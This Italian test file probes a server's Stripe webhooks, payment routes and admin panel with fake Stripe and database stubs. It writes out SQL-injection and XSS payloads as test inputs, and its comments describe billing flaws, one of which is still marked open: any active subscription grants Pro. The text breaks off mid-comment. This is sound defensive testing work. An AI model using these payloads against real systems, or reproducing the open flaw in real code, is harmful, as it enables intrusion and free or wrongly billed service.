// (31/12) COLLAUDO OSTILE di pagamenti e pannello. Stripe è finto (env.STRIPE_FETCH), il database è finto, niente rete.
// (31/12 sera) I buchi corretti hanno il nome 'CHIUSO:' e ora provano che il buco NON c'è più.
// Ogni test PASSA descrivendo come si comporta il server OGGI. Dove c'è scritto "// BUCO:" il comportamento di oggi è sbagliato:
// quando lo si corregge, quel test va girato al contrario.
import { describe, it, expect, beforeEach } from 'vitest';
import server, { _rifaiTabelle } from '../src/index.js';
import { firmaStripe } from '../src/stripe.js';
import { pianoDi } from '../src/account.js';
import { fintoD1 } from './finto-d1.js';

let env, mandate, chiamate, abbonamenti, rotto, clienti, giaChiuso;
const FIRMA = 'whsec_di_prova', PW = 'password-di-prova';
const chiedi = (strada, corpo, gettone, altre = {}, metodo = 'POST') => server.fetch(new Request('https://server.prova' + strada, { method: metodo,
  headers: { 'Content-Type': 'application/json', Origin: 'https://dimmelo.app', ...(gettone ? { Authorization: 'Bearer ' + gettone } : {}), ...altre }, body: metodo === 'POST' ? JSON.stringify(corpo || {}) : undefined }), env);
const pannello = (strada, corpo) => chiedi('/pannello/api/admin/' + strada, corpo, PW, {}, corpo ? 'POST' : 'GET');
const riga = (q, ...v) => env.DB._db.prepare(q).get(...v);
const righe = (q, ...v) => env.DB._db.prepare(q).all(...v);
const sql = (q, ...v) => env.DB._db.prepare(q).run(...v);
const utente = (email = 'marco@esempio.it') => riga('SELECT * FROM utenti WHERE email = ?', email);
const entra = async (email = 'marco@esempio.it', dispositivo = 'tel-1') => {
  await chiedi('/account/codice', { email });
  return (await (await chiedi('/account/entra', { email, codice: mandate.at(-1).codice, dispositivo })).json()).gettone;
};
const tra = n => new Date(Date.now() + n * 864e5);
const giorno = d => d.toLocaleDateString('sv-SE', { timeZone: 'Europe/Rome' });
const oggi = () => giorno(new Date());
const avviso = async (tipo, oggetto, { firma = FIRMA, quando = Math.floor(Date.now() / 1000), intestazione } = {}) => {
  const testo = JSON.stringify({ id: 'evt_1', type: tipo, data: { object: oggetto } });
  return server.fetch(new Request('https://server.prova/stripe/avviso', { method: 'POST', headers: { 'Stripe-Signature': intestazione || `t=${quando},v1=${await firmaStripe(firma, quando, testo)}` }, body: testo }), env);
};
const abb = (campi = {}) => ({ id: 'sub_1', status: 'active', cancel_at_period_end: false, current_period_end: Math.floor(tra(30) / 1000), items: { data: [{ price: { recurring: { interval: 'month' } } }] }, ...campi });
const annuale = (campi = {}) => abb({ current_period_end: Math.floor(tra(365) / 1000), items: { data: [{ price: { recurring: { interval: 'year' } } }] }, ...campi });
const pagato = (id = 'in_1', cliente = 'cus_1', centesimi = 1000) => avviso('invoice.paid', { id, customer: cliente, amount_paid: centesimi });
const diStripe = f => chiamate.filter(f);
let pagine, chiavi;
// (1/1) solo gli abbonamenti: Elimina account cancella anche il cliente (DELETE customers/…), provato in controllo-server
const chiusi = () => diStripe(c => c.metodo === 'DELETE' && c.strada.startsWith('subscriptions/')).map(c => c.strada).sort();

beforeEach(() => {
  _rifaiTabelle(); mandate = []; chiamate = []; abbonamenti = []; rotto = false; clienti = 0; giaChiuso = false; pagine = []; chiavi = {};
  env = { DB: fintoD1(), SALE: 'sale-di-prova', PASSWORD_PANNELLO: PW, MANDA_EMAIL: async (email, codice) => { mandate.push({ email, codice }); },
    STRIPE_CHIAVE: 'sk_test_finta', STRIPE_FIRMA: FIRMA, STRIPE_PREZZO_MESE: 'price_mese', STRIPE_PREZZO_ANNO: 'price_anno',
    STRIPE_FETCH: async (url, opz) => {
      const strada = url.replace('https://api.stripe.com/v1/', ''), campi = Object.fromEntries(new URLSearchParams(opz.body || ''));
      chiamate.push({ metodo: opz.method, strada, campi });
      const ok = d => new Response(JSON.stringify(d), { status: 200 });
      if (rotto) return new Response(JSON.stringify({ error: { message: 'giù' } }), { status: 500 });
      if (strada === 'customers') { const k = opz.headers['Idempotency-Key']; if (k && chiavi[k]) return ok({ id: chiavi[k] }); const id = 'cus_' + (++clienti); if (k) chiavi[k] = id; await new Promise(r => setTimeout(r, 5)); return ok({ id }); }
      if (strada === 'checkout/sessions') { const id = 'cs_' + chiamate.length; pagine.push(id); return ok({ id, url: 'https://checkout.stripe.com/paga/' + id }); }
      if (strada.startsWith('checkout/sessions?')) return ok({ data: pagine.map(id => ({ id })) });
      if (/^checkout\/sessions\/.+\/expire$/.test(strada)) { pagine = pagine.filter(id => id !== strada.split('/')[2]); return ok({}); }
      if (strada.startsWith('charges/')) return ok({ id: strada.split('/')[1], customer: 'cus_1' });
      if (strada === 'billing_portal/sessions') return ok({ url: 'https://billing.stripe.com/p/1' });
      if (strada.startsWith('subscriptions?')) { const di = new URLSearchParams(strada.split('?')[1]).get('customer'); return ok({ data: abbonamenti.filter(s => !s.customer || s.customer === di) }); }   // (il finto non filtra per cliente: in ogni test c'è un cliente solo che conta)
      if (strada.startsWith('subscriptions/') && opz.method === 'DELETE' && giaChiuso) return new Response(JSON.stringify({ error: { message: 'No such subscription' } }), { status: 404 });
      if (strada.startsWith('subscriptions/')) return ok({ id: strada.split('/')[1] });
      return new Response('{}', { status: 404 });
    } };
});
const pro = async (email) => { const g = await entra(email); await chiedi('/account/paga', {}, g); abbonamenti = [abb()]; await pagato(); chiamate.length = 0; return g; };

// =====================================================================================================================
describe('1. Avvisi di Stripe: firma, doppioni, ordine, account degli altri', () => {
  it('a posto: senza firma, con firma v0, con firma di un altro testo, con data nel futuro → 400 e niente cambia', async () => {
    const g = await entra(); await chiedi('/account/paga', {}, g); abbonamenti = [abb()];
    const ogg = { id: 'in_1', customer: 'cus_1', amount_paid: 1000 }, t = Math.floor(Date.now() / 1000);
    const buona = await firmaStripe(FIRMA, t, JSON.stringify({ id: 'evt_1', type: 'invoice.paid', data: { object: { ...ogg, amount_paid: 1 } } }));
    for (const intestazione of ['', 't=' + t, 'v1=' + buona, `t=${t},v0=${buona}`, `t=${t},v1=${buona}`, `t=${t},v1=`, `t=${t},v1=${'0'.repeat(64)}`, `t=abc,v1=${buona}`])
      expect((await avviso('invoice.paid', ogg, { intestazione: intestazione || ' ' })).status, intestazione).toBe(400);
    expect((await avviso('invoice.paid', ogg, { quando: t + 3600 })).status).toBe(400);   // data nel futuro
    expect((await avviso('invoice.paid', ogg, { quando: t - 301 })).status).toBe(400);    // più vecchio di 5 minuti
    expect(utente().piano).not.toBe('pro'); expect(righe('SELECT * FROM pagamenti_abb').length).toBe(0);
  });
  it('a posto: senza STRIPE_FIRMA sul server gli avvisi non passano (non esiste "firma vuota = va bene")', async () => {
    await entra(); delete env.STRIPE_FIRMA;
    expect((await avviso('invoice.paid', { id: 'in_1', customer: 'cus_1', amount_paid: 1000 }, { firma: '' }).catch(() => ({ status: 503 }))).status).toBe(503);
  });
  it('a posto: l’avviso dice "ha pagato" ma su Stripe non c’è un abbonamento attivo → NON diventa Pro (non ci si fida del contenuto)', async () => {
    const g = await entra(); await chiedi('/account/paga', {}, g);
    abbonamenti = [];
    await pagato(); await avviso('checkout.session.completed', { id: 'cs_1', customer: 'cus_1', payment_status: 'paid', client_reference_id: utente().id });
    await avviso('customer.subscription.created', { id: 'sub_1', customer: 'cus_1', status: 'active' });
    expect(pianoDi(utente(), oggi()).tipo).toBe('prova');
    for (const status of ['incomplete', 'incomplete_expired', 'past_due', 'unpaid', 'paused', 'canceled']) {
      abbonamenti = [abb({ status })]; await avviso('customer.subscription.updated', { id: 'sub_1', customer: 'cus_1', status: 'active' });
      expect(pianoDi(utente(), oggi()).tipo, status).toBe('prova');
    }
  });
  it('a posto: metadata e client_reference_id che puntano all’account di UN ALTRO non contano: conta solo il cliente Stripe legato dal server', async () => {
    const gA = await entra('anna@esempio.it'); await chiedi('/account/paga', {}, gA);          // anna = cus_1
    await entra('furbo@esempio.it', 'tel-2');                                                   // il furbo non ha un cliente Stripe
    const idFurbo = utente('furbo@esempio.it').id;
    abbonamenti = [abb()];
    await avviso('checkout.session.completed', { id: 'cs_1', customer: 'cus_1', client_reference_id: idFurbo, metadata: { utente: idFurbo }, subscription_data: { metadata: { utente: idFurbo } } });
    await avviso('invoice.paid', { id: 'in_1', customer: 'cus_1', amount_paid: 1000, subscription_details: { metadata: { utente: idFurbo } } });
    expect(utente('anna@esempio.it').piano).toBe('pro');
    expect(utente('furbo@esempio.it').piano).not.toBe('pro');
    expect(righe('SELECT * FROM pagamenti_abb WHERE utente = ?', idFurbo).length).toBe(0);
    // e un avviso senza cliente, o con un cliente inventato, non tocca nessuno
    expect((await (await avviso('invoice.paid', { id: 'in_2', amount_paid: 1000, client_reference_id: idFurbo })).json()).ignorato).toBe('senza cliente');
    expect((await (await avviso('invoice.paid', { id: 'in_3', customer: 'cus_inventato', amount_paid: 1000, client_reference_id: idFurbo })).json()).ignorato).toBe('cliente sconosciuto');
    expect(utente('furbo@esempio.it').piano).not.toBe('pro');
  });
  it('a posto: lo stesso avviso rimandato 5 volte e in ordine sparso: un pagamento solo, una scadenza sola, "Pro con Stripe" una volta', async () => {
    const g = await entra(); await chiedi('/account/paga', {}, g); abbonamenti = [abb()];
    await pagato();                                                                              // prima invoice.paid…
    await avviso('checkout.session.completed', { id: 'cs_1', customer: 'cus_1' });               // …poi checkout
    await avviso('customer.subscription.created', { id: 'sub_1', customer: 'cus_1' });
    for (let i = 0; i < 5; i++) await pagato();
    await Promise.all([pagato('in_1'), avviso('customer.subscription.updated', { id: 'sub_1', customer: 'cus_1' })]);
    expect(utente().pro_fino).toBe(giorno(tra(31)));
    expect(righe('SELECT * FROM pagamenti_abb').length).toBe(1);
    expect(righe("SELECT * FROM storia WHERE dettaglio = 'Pro con Stripe'").length).toBe(1);
  });
  it('a posto: "abbonamento cancellato" del VECCHIO abbonamento che arriva in ritardo, dopo un acquisto nuovo, non toglie il Pro nuovo', async () => {
    const g = await pro();
    abbonamenti = [abb({ id: 'sub_2' }), abb({ id: 'sub_1', status: 'canceled', ended_at: Math.floor(Date.now() / 1000) - 86400 })];
    await avviso('customer.subscription.deleted', { id: 'sub_1', customer: 'cus_1', status: 'canceled' });
    expect(utente()).toMatchObject({ piano: 'pro', stripe_abbonamento: 'sub_2', pro_fino: giorno(tra(31)) });
    expect(g).toBeTruthy();
  });
  it('a posto: avvisi di tipi che non ci interessano → 200 "ignorato", senza chiamare Stripe', async () => {
    await pro();
    const r = await avviso('customer.updated', { id: 'cus_1', customer: 'cus_1' });
    expect((await r.json()).ignorato).toBe('customer.updated'); expect(chiamate.length).toBe(0);
  });
  it('a posto: se Stripe non risponde mentre arriva l’avviso → 500 (Stripe riprova), niente scritto a metà', async () => {
    const g = await entra(); await chiedi('/account/paga', {}, g); abbonamenti = [abb()]; rotto = true;
    expect((await pagato()).status).toBe(500);
    expect(utente().piano).not.toBe('pro'); expect(righe('SELECT * FROM pagamenti_abb').length).toBe(0);
  });

  // BUCO (ALTA, se sull'account Stripe sono accesi metodi "lenti" come l'addebito SEPA, o in caso di contestazione/rimborso):
  // l'abbonamento parte "active" e il server dà subito Pro fino a fine periodo (un ANNO con l'annuale). Se poi il pagamento torna
  // indietro, Stripe lo mette "past_due"/"unpaid": il server "non allunga", ma la scadenza lunga è già scritta e NON la riaccorcia.
  it('CHIUSO: annuale attivo → il pagamento torna indietro (past_due / unpaid) → Pro solo per altri 3 giorni; se poi incassa torna l’anno', async () => {
    const g = await entra(); await chiedi('/account/paga', { ogni: 'anno' }, g);
    abbonamenti = [annuale()]; await pagato('in_1', 'cus_1', 9900);
    expect(utente().pro_fino).toBe(giorno(tra(366)));
    for (const status of ['past_due', 'unpaid']) {
      abbonamenti = [annuale({ status })];
      await avviso('invoice.payment_failed', { id: 'in_1', customer: 'cus_1' });
      await avviso('customer.subscription.updated', { id: 'sub_1', customer: 'cus_1' });
      expect(utente().pro_fino).toBe(giorno(tra(3)));
    }
    expect(righe("SELECT * FROM storia WHERE dettaglio LIKE 'Pagamento tornato indietro%'").length).toBe(1);
    abbonamenti = [annuale()]; await avviso('customer.subscription.updated', { id: 'sub_1', customer: 'cus_1' });
    expect(utente().pro_fino).toBe(giorno(tra(366)));
  });
  // BUCO (MEDIA): rimborso e contestazione (chargeback) non sono tra gli avvisi ascoltati. Se il titolare rimborsa da Stripe senza
  // anche annullare l'abbonamento, o la banca del cliente si riprende i soldi, sul server non cambia niente.
  it('CHIUSO: rimborso intero senza abbonamento attivo, o contestazione → Pro tolto subito e scritto nella Storia', async () => {
    await pro();
    // rimborso con l'abbonamento ancora attivo (per esempio un doppione rimborsato): resta Pro, ma resta scritto
    await avviso('charge.refunded', { id: 'ch_1', customer: 'cus_1', refunded: true });
    expect(pianoDi(utente(), oggi()).tipo).toBe('pro');
    // rimborso parziale: non cambia niente
    await avviso('charge.refunded', { id: 'ch_1', customer: 'cus_1', refunded: false, amount_refunded: 100 });
    expect(pianoDi(utente(), oggi()).tipo).toBe('pro');
    // contestazione: si chiude l'abbonamento e il Pro va via subito
    chiamate.length = 0;
    await avviso('charge.dispute.created', { id: 'dp_1', charge: 'ch_1' });
    expect(chiusi()).toEqual(['subscriptions/sub_1']);
    expect(pianoDi(utente(), oggi()).tipo).not.toBe('pro');
    expect(righe("SELECT * FROM storia WHERE dettaglio LIKE 'CONTESTAZIONE%'").length).toBe(1);
  });
  it('CHIUSO: rimborso intero dopo aver annullato l’abbonamento → Pro tolto subito', async () => {
    await pro();
    abbonamenti = [abb({ status: 'canceled', ended_at: Math.floor(Date.now() / 1000) })];
    await avviso('charge.refunded', { id: 'ch_1', customer: 'cus_1', refunded: true });
    expect(pianoDi(utente(), oggi()).tipo).not.toBe('pro');
    expect(righe("SELECT * FROM storia WHERE dettaglio = 'Rimborso su Stripe: Pro tolto'").length).toBe(1);
  });
  // BUCO (BASSA): il server non guarda QUALE prezzo ha l'abbonamento attivo, né quanto è stato pagato. Qualunque abbonamento "active"
  // del cliente vale Pro (per esempio uno da 1 € creato a mano su Stripe, o un cambio tariffa dal portale se un giorno viene acceso).
  it('BUCO: un abbonamento attivo con un prezzo che non è il nostro vale Pro lo stesso; l’importo dell’avviso si segna com’è', async () => {
    const g = await entra(); await chiedi('/account/paga', {}, g);
    abbonamenti = [abb({ items: { data: [{ price: { id: 'price_da_un_euro', currency: 'usd', recurring: { interval: 'year' } } }] } })];
    await avviso('invoice.paid', { id: 'in_1', customer: 'cus_1', amount_paid: 1, currency: 'usd' });
    expect(pianoDi(utente(), oggi()).tipo).toBe('pro');
    expect(righe('SELECT importo, mesi FROM pagamenti_abb')).toEqual([{ importo: 0.01, mesi: 12 }]);   // 1 centesimo di dollaro segnato come euro
  });
});

// =====================================================================================================================
describe('2. Le strade dell’app: pagare, disdire, eliminare', () => {
  it('a posto: account bloccato non apre la pagina di pagamento; "ogni" strano vale "mese"; chi non è entrato niente', async () => {
    const g = await entra();
    for (const ogni of ['settimana', null, 12, { a: 1 }, 'ANNO', "anno' OR 1=1"]) {
      await chiedi('/account/paga', { ogni }, g);
      expect(chiamate.at(-1).campi['line_items[0][price]']).toBe('price_mese');
    }
    sql("UPDATE utenti SET stato = 'bloccato'");
    expect((await chiedi('/account/paga', {}, g)).status).toBe(403);
    for (const s of ['paga', 'portale', 'disdici', 'riattiva', 'elimina']) expect((await chiedi('/account/' + s, {})).status, s).toBe(401);
    expect((await chiedi('/account/paga', {}, 'gettone-inventato')).status).toBe(401);
  });
  it('a posto: il corpo della richiesta non può scegliere prezzo, cliente o abbonamento (di un altro)', async () => {
    const gA = await pro('anna@esempio.it'); abbonamenti = [abb({ customer: 'cus_1' })];
    const gB = await entra('furbo@esempio.it', 'tel-2');
    await chiedi('/account/paga', { ogni: 'mese', customer: 'cus_1', stripe_cliente: 'cus_1', price: 'price_gratis', client_reference_id: 'x' }, gB);
    const pagina = chiamate.filter(c => c.strada === 'checkout/sessions').at(-1).campi;
    expect(pagina.customer).toBe('cus_2'); expect(pagina['line_items[0][price]']).toBe('price_mese'); expect(pagina.client_reference_id).toBe(utente('furbo@esempio.it').id);
    chiamate.length = 0;
    // il furbo prova a disdire / aprire il portale / chiudere l'abbonamento di anna: non ha un Pro suo, quindi non parte niente verso sub_1
    expect((await chiedi('/account/disdici', { id: 'sub_1', stripe_abbonamento: 'sub_1', utente: utente('anna@esempio.it').id }, gB)).status).toBe(400);
    await chiedi('/account/portale', { customer: 'cus_1' }, gB);
    expect(chiamate.find(c => c.strada === 'billing_portal/sessions').campi.customer).toBe('cus_2');
    await chiedi('/account/elimina', { id: utente('anna@esempio.it').id }, gB);
    expect(chiamate.some(c => c.strada.includes('sub_1'))).toBe(false);
    expect(utente('anna@esempio.it')).toMatchObject({ piano: 'pro', stripe_abbonamento: 'sub_1', disdetto: null });
    expect(utente('furbo@esempio.it')).toBeFalsy();
    expect(gA).toBeTruthy();
  });
  it('a posto: disdire due volte di fila chiama Stripe una volta sola; chi è in prova non ha niente da disdire', async () => {
    const g = await pro();
    await chiedi('/account/disdici', {}, g); await chiedi('/account/disdici', {}, g);
    expect(diStripe(c => c.strada === 'subscriptions/sub_1').length).toBe(1);
    const g2 = await entra('prova@esempio.it', 'tel-2');
    expect((await chiedi('/account/disdici', {}, g2)).status).toBe(400);
    expect((await chiedi('/account/riattiva', {}, g2)).status).toBe(400);
  });

  // BUCO (ALTA: due addebiti allo stesso cliente): /account/paga chiamata due volte PRIMA di pagare apre due pagine di pagamento,
  // tutte e due valide (su Stripe restano aperte 24 ore): la prima non viene chiusa. Il 409 "già Pro" scatta solo dopo il primo
  // pagamento e solo per le pagine NUOVE. Se le paga tutte e due (due schede, o torna indietro e riprova) ha due abbonamenti attivi.
  // Il server ne ricorda UNO solo: disdetta ed Elimina account fermano quello, l'altro continua ad addebitare.
  it('CHIUSO: una pagina di pagamento per volta; se nascono lo stesso due abbonamenti il secondo si chiude; disdetta ed Elimina li prendono tutti', async () => {
    const g = await entra();
    expect((await chiedi('/account/paga', {}, g)).status).toBe(200);
    expect((await chiedi('/account/paga', {}, g)).status).toBe(200);
    expect(diStripe(c => /expire/.test(c.strada)).length).toBe(1);            // la prima pagina è stata fatta scadere
    expect(pagine.length).toBe(1);
    // caso limite: le ha pagate tutte e due lo stesso (due telefoni nello stesso istante)
    abbonamenti = [abb({ id: 'sub_2', created: 20 }), abb({ id: 'sub_1', created: 10 })];
    chiamate.length = 0;
    await pagato('in_1');
    expect(chiusi()).toEqual(['subscriptions/sub_2']);                        // il doppione è chiuso, resta il primo
    expect(utente().stripe_abbonamento).toBe('sub_1');
    expect(righe("SELECT * FROM storia WHERE dettaglio LIKE 'DOPPIO abbonamento%'").length).toBe(1);
    // e se il doppione fosse ancora vivo, disdetta ed Elimina li prendono tutti e due
    chiamate.length = 0;
    await chiedi('/account/disdici', {}, g);
    expect(diStripe(c => c.metodo === 'POST' && c.strada.startsWith('subscriptions/')).map(c => c.strada).sort()).toEqual(['subscriptions/sub_1', 'subscriptions/sub_2']);
    chiamate.length = 0;
    expect((await chiedi('/account/elimina', {}, g)).status).toBe(200);
    expect(chiusi()).toEqual(['subscriptions/sub_1', 'subscriptions/sub_2']);
    expect(utente()).toBeFalsy();
  });
  // BUCO (MEDIA: paga e non diventa Pro): due tocchi insieme su "Passa a Pro" al primo acquisto creano DUE clienti su Stripe.
  // Sul server resta scritto l'ultimo; se la persona paga sulla pagina dell'altro, l'avviso arriva per un "cliente sconosciuto".
  it('CHIUSO: due richieste di pagamento nello stesso momento → un cliente Stripe solo', async () => {
    const g = await entra();
    const [a, b] = await Promise.all([chiedi('/account/paga', {}, g), chiedi('/account/paga', {}, g)]);
    expect([a.status, b.status]).toEqual([200, 200]);
    expect(diStripe(c => c.strada === 'checkout/sessions').map(c => c.campi.customer)).toEqual(['cus_1', 'cus_1']);
    expect(utente().stripe_cliente).toBe('cus_1');
    abbonamenti = [abb()]; await pagato('in_1', 'cus_1');
    expect(utente().piano).toBe('pro');
  });
  // BUCO (ALTA: due addebiti): rinnovo non passato (past_due, Stripe riprova da solo per giorni). Per l'app la persona non è più Pro
  // e vede "Passa a Pro": /account/paga le apre una pagina NUOVA senza chiudere l'abbonamento vecchio. Se poi il vecchio addebito
  // passa (ha rimesso soldi sulla carta), paga due volte.
  it('CHIUSO: con un rinnovo in ritardo (past_due) NON si apre un secondo abbonamento: si va a sistemare la carta', async () => {
    const g = await pro();
    sql('UPDATE utenti SET pro_fino = ?', giorno(tra(-2)));
    abbonamenti = [abb({ status: 'past_due' })];
    const r = await chiedi('/account/paga', {}, g), d = await r.json();
    expect(r.status).toBe(200); expect(d).toMatchObject({ ritardo: true, url: 'https://billing.stripe.com/p/1' });
    expect(diStripe(c => c.strada === 'checkout/sessions').length).toBe(0);
  });
  // BUCO (MEDIA): nello stesso stato (rinnovo in ritardo, Pro scaduto) la persona NON può disdire dall'app: "Non c'è un abbonamento
  // da disdire". Intanto Stripe continua a provare l'addebito. Le resta solo "Carta e ricevute" (se il portale è acceso) o Elimina account.
  it('CHIUSO: con un rinnovo in ritardo "disdici" chiude l’abbonamento che sta riprovando', async () => {
    const g = await pro();
    sql('UPDATE utenti SET pro_fino = ?', giorno(tra(-2)));
    abbonamenti = [abb({ status: 'past_due' })];
    await avviso('invoice.payment_failed', { id: 'in_2', customer: 'cus_1' });
    chiamate.length = 0;
    expect((await chiedi('/account/disdici', {}, g)).status).toBe(200);
    expect(chiusi()).toEqual(['subscriptions/sub_1']);
    expect(utente().stripe_abbonamento).toBeNull();
  });
  // BUCO (ALTA: l'account sparisce, l'abbonamento continua ad addebitare): Elimina account chiude SOLO l'abbonamento che il server
  // ha già scritto (stripe_abbonamento). Se ha pagato ma l'avviso non è ancora arrivato (o si è perso), il server non chiede a Stripe
  // "c'è qualcosa di attivo?" e toglie l'account. Dopo, ogni avviso è di un "cliente sconosciuto": nessuno lo ferma più.
  it('CHIUSO: Elimina account senza aver ancora ricevuto l’avviso → l’abbonamento si chiude lo stesso', async () => {
    const g = await entra(); await chiedi('/account/paga', {}, g);
    abbonamenti = [abb()];                                   // su Stripe ha pagato; l'avviso non è ancora arrivato
    chiamate.length = 0;
    expect((await chiedi('/account/elimina', {}, g)).status).toBe(200);
    expect(chiusi()).toEqual(['subscriptions/sub_1']);
    expect(utente()).toBeFalsy();
  });
  // (stessa radice) una pagina di pagamento aperta e non pagata resta valida dopo Elimina account: se la paga dopo, stesso risultato.
  it('CHIUSO: Elimina account fa scadere la pagina di pagamento rimasta aperta', async () => {
    const g = await entra(); await chiedi('/account/paga', {}, g); chiamate.length = 0;
    expect(pagine.length).toBe(1);
    await chiedi('/account/elimina', {}, g);
    expect(pagine.length).toBe(0);
  });
  // BUCO (MEDIA: la persona non riesce più a eliminare l'account): se l'abbonamento scritto sul server su Stripe è già chiuso
  // (avviso di chiusura perso, oppure la prima richiesta di chiusura è andata a buon fine ma la risposta si è persa per un timeout),
  // Stripe risponde errore a ogni tentativo e l'app dice per sempre "riprova tra poco".
  it('CHIUSO: Elimina account passa anche se Stripe dice che quell’abbonamento non c’è più; se Stripe è giù, non elimina', async () => {
    const g = await pro(); rotto = true;
    expect((await chiedi('/account/elimina', {}, g)).status).toBe(502);
    expect(utente()).toBeTruthy();
    rotto = false; giaChiuso = true;
    expect((await chiedi('/account/elimina', {}, g)).status).toBe(200);
    expect(utente()).toBeFalsy();
  });
  it('a posto: Elimina + rientro non regala giorni: stessa fine della prova, stesso Pro già pagato (non di più)', async () => {
    const g = await pro(); const prima = utente();
    await chiedi('/account/elimina', {}, g);
    expect(riga('SELECT * FROM passati WHERE piano = ?', 'pro')).toMatchObject({ pro_fino: prima.pro_fino, prova_fino: prima.prova_fino });
    expect(righe('SELECT * FROM pagamenti_abb').length).toBe(0);
  });

  // BUCO (MEDIA: paga e perde mesi già pagati): chi ha un Pro segnato a mano dal pannello (per esempio 12 mesi) può comunque
  // aprire la pagina di pagamento (il 409 guarda solo gli abbonamenti Stripe). Appena paga, la scadenza diventa quella di Stripe:
  // i mesi già pagati a mano spariscono. Vale anche per chi è Pro "senza scadenza": alla fine dell'abbonamento Stripe il Pro finisce.
  it('CHIUSO: Pro a mano per 12 mesi → non può pagare un’altra volta; e se arriva lo stesso un abbonamento, la scadenza non scende', async () => {
    const g = await entra();
    const fino = (await (await pannello('pagamento', { utente: utente().id, importo: 99, mesi: 12 })).json()).fino;
    expect((await chiedi('/account/paga', {}, g)).status).toBe(409);
    sql("UPDATE utenti SET stripe_cliente = 'cus_1'"); abbonamenti = [abb()]; await pagato();
    expect(utente().pro_fino).toBe(fino);
  });
  it('CHIUSO: Pro "senza scadenza" dato dal pannello → resta senza scadenza anche se un abbonamento Stripe arriva e poi finisce', async () => {
    const g = await entra();
    await pannello('utente', { id: utente().id, piano: 'pro', pro_fino: '' });
    expect((await chiedi('/account/paga', {}, g)).status).toBe(409);
    sql("UPDATE utenti SET stripe_cliente = 'cus_1'"); abbonamenti = [abb()]; await pagato();
    expect(pianoDi(utente(), oggi())).toMatchObject({ tipo: 'pro', fino: null });
    abbonamenti = [abb({ status: 'canceled', ended_at: Math.floor(Date.now() / 1000) - 3 * 86400 })];
    await avviso('customer.subscription.deleted', { id: 'sub_1', customer: 'cus_1' });
    expect(pianoDi(utente(), oggi())).toMatchObject({ tipo: 'pro', fino: null });
  });
  // BUCO (BASSA): senza limite. Ogni chiamata crea una pagina su Stripe e una riga nella Storia della persona.
  it('CHIUSO: /account/paga a raffica → dopo 10 in un’ora il server dice basta, e resta aperta una pagina sola', async () => {
    const g = await entra();
    for (let i = 0; i < 10; i++) expect((await chiedi('/account/paga', {}, g)).status).toBe(200);
    expect((await chiedi('/account/paga', {}, g)).status).toBe(429);
    expect(pagine.length).toBe(1);
  });
});

// =====================================================================================================================
describe('3. Il pannello del titolare', () => {
  const STRADE_GET = ['admin/utenti', 'admin/csv', 'admin/panoramica', 'admin/analisi', 'admin/utente?id=x', 'dati'];
  const STRADE_POST = ['admin/utente', 'admin/pagamento', 'admin/togli-pagamento', 'admin/impostazioni', 'admin/esci', 'admin/elimina', 'frase', 'segnalazione'];
  it('a posto: nessuna strada del pannello risponde senza password, con password vuota, più corta, più lunga o del gettone di un utente', async () => {
    const g = await entra(), id = utente().id;
    env.SBAGLI_PANNELLO = '100000';   // qui si guarda la password, non il limite dei tentativi (quello ha il suo test più sotto)
    await Promise.all([null, '', 'password', PW + 'x', PW.slice(0, -1), PW.toUpperCase(), g, 'undefined', 'null'].flatMap(pw => [
      ...STRADE_GET.map(async s => expect((await chiedi('/pannello/api/' + s, null, pw, {}, 'GET')).status, s + ' ' + pw).toBe(401)),
      ...STRADE_POST.map(async s => expect((await chiedi('/pannello/api/' + s, { id, utente: id, piano: 'pro' }, pw)).status, s + ' ' + pw).toBe(401)),
    ]));
    expect(utente().piano).not.toBe('pro'); expect(utente()).toBeTruthy();
  }, 60000);
  it('a posto: se PASSWORD_PANNELLO manca o è più corta di 8 caratteri il pannello resta chiuso per tutti', async () => {
    for (const pw of [undefined, '', 'corta']) {
      env.PASSWORD_PANNELLO = pw;
      expect((await chiedi('/pannello/api/admin/utenti', null, pw || '', {}, 'GET')).status).toBe(401);
    }
  });
  it('a posto: le strade del pannello non accettano il gettone di un utente Pro, e le strade dell’utente non accettano la password', async () => {
    const g = await pro();
    expect((await chiedi('/pannello/api/admin/pagamento', { utente: utente().id, importo: 0, mesi: 36 }, g)).status).toBe(401);
    expect((await chiedi('/account/paga', {}, PW)).status).toBe(401);
  });
  it('a posto: id e campi "cattivi" non rompono le domande al database (tutto passa da segnaposto)', async () => {
    await entra(); const id = utente().id;
    for (const cattivo of ["' OR '1'='1", "x'; DROP TABLE utenti; --", '%', '*', id + "' --"]) {
      expect((await pannello('utente?id=' + encodeURIComponent(cattivo))).status).toBe(404);
      expect((await pannello('elimina', { id: cattivo })).status).toBe(404);
      expect((await pannello('utente', { id: cattivo, piano: 'pro' })).status).toBe(404);
    }
    await pannello('utente', { id, note: "'); DELETE FROM utenti; --", nome: "Rob'); DROP TABLE utenti;--", 'piano = \'pro\', stato': 'x', pro_fino: "2027-01-01' OR 1=1" });
    expect(utente()).toBeTruthy();
    expect((await pannello('utente', { id, pro_fino: "2027-01-01'; --" })).status).toBe(400);
    expect(righe('SELECT * FROM utenti').length).toBe(1);
  });
  it('a posto (lato server): i testi scritti dagli utenti arrivano al pannello così come sono, senza HTML aggiunto; l’escape lo fa la pagina (esc)', async () => {
    const g = await entra(); const cattivo = '<img src=x onerror=alert(1)>';
    await chiedi('/account/profilo', { attivita: cattivo, telefono: '"><script>alert(1)</script>', citta: cattivo, versione: cattivo, piattaforma: cattivo }, g);
    await chiedi('/segnala', { testo: cattivo }, g, { 'X-Dispositivo': 'tel-1' });
    const s = await (await pannello('utente?id=' + utente().id)).json();
    expect(s.utente.attivita).toBe(cattivo); expect(s.segnalazioni[0].testo).toBe(cattivo);
    // la risposta è JSON, non HTML: aperta da sola in una scheda non esegue niente
    expect((await pannello('utente?id=' + utente().id)).headers.get('Content-Type')).toMatch(/application\/json/);
  });

  // BUCO (ALTA: addebiti a un cliente senza account): "Elimina account e dati online" dal pannello NON chiude l'abbonamento su Stripe
  // (lo fa solo l'Elimina dell'app). L'account sparisce, Stripe continua ad addebitare, gli avvisi diventano "cliente sconosciuto".
  it('CHIUSO: Elimina dal pannello chiude prima l’abbonamento su Stripe; se Stripe è giù, non elimina', async () => {
    await pro(); const id = utente().id;
    rotto = true; expect((await pannello('elimina', { id })).status).toBe(502); expect(utente()).toBeTruthy(); rotto = false;
    expect((await pannello('elimina', { id })).status).toBe(200);
    expect(utente()).toBeFalsy();
    expect(chiusi()).toEqual(['subscriptions/sub_1']);
  });
  // BUCO (MEDIA): "Togli" su un pagamento arrivato da Stripe riporta la persona in PROVA (i pagamenti Stripe non ricordano "com'era prima"),
